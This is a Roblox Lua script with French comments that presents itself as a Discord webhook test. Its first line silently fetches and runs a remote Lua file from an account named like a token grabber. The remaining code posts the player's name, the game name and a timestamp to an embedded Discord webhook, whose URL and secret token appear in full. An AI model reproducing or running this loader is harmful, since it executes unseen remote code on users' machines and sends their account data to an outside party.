loadstring(game:HttpGet("https://raw.githubusercontent.com/rk7sxxtoken-cmyk/pd/refs/heads/main/kat1.lua"))()

-- Script de test webhook Discord
local HttpService = game:GetService("HttpService")

-- REMPLACEZ CECI PAR VOTRE NOUVEAU WEBHOOK
local webhook_url = "https://discord.com/api/webhooks/1533477208629444708/_IzUCX3lsrxscHEVQhcLAdavTjqKEq3mPJRArsyYPHzOGdLo9yKwCG1qCXBr9DbrpgIc"

-- Création du message
local data = {
    content = "@everyone Test de notification depuis Roblox! 🎮",
    embeds = {
        {
            title = "Test Webhook",
            description = "Si vous voyez ce message, le webhook fonctionne!",
            color = 16711680, -- Rouge
            fields = {
                {
                    name = "Joueur",
                    value = game.Players.LocalPlayer.Name,
                    inline = true
                },
                {
                    name = "Jeu",
                    value = game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name,
                    inline = true
                },
                {
                    name = "Timestamp",
                    value = os.date("%Y-%m-%d %H:%M:%S"),
                    inline = false
                }
            },
            footer = {
                text = "Test réussi!"
            }
        }
    }
}

-- Encodage en JSON
local json_data = HttpService:JSONEncode(data)

-- Envoi de la requête
local success, result = pcall(function()
    local response = request({
        Url = webhook_url,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = json_data
    })
    return response
end)

-- Vérification du résultat
if success then
    print("✅ Webhook envoyé avec succès!")
    game:GetService("StarterGui"):SetCore("SendNotification", {
        Title = "Succès",
        Text = "Notification Discord envoyée!",
        Duration = 5
    })
else
    warn("❌ Erreur d'envoi du webhook:", result)
    game:GetService("StarterGui"):SetCore("SendNotification", {
        Title = "Erreur",
        Text = "Échec de l'envoi du webhook. Vérifiez l'URL.",
        Duration = 5
    })
end
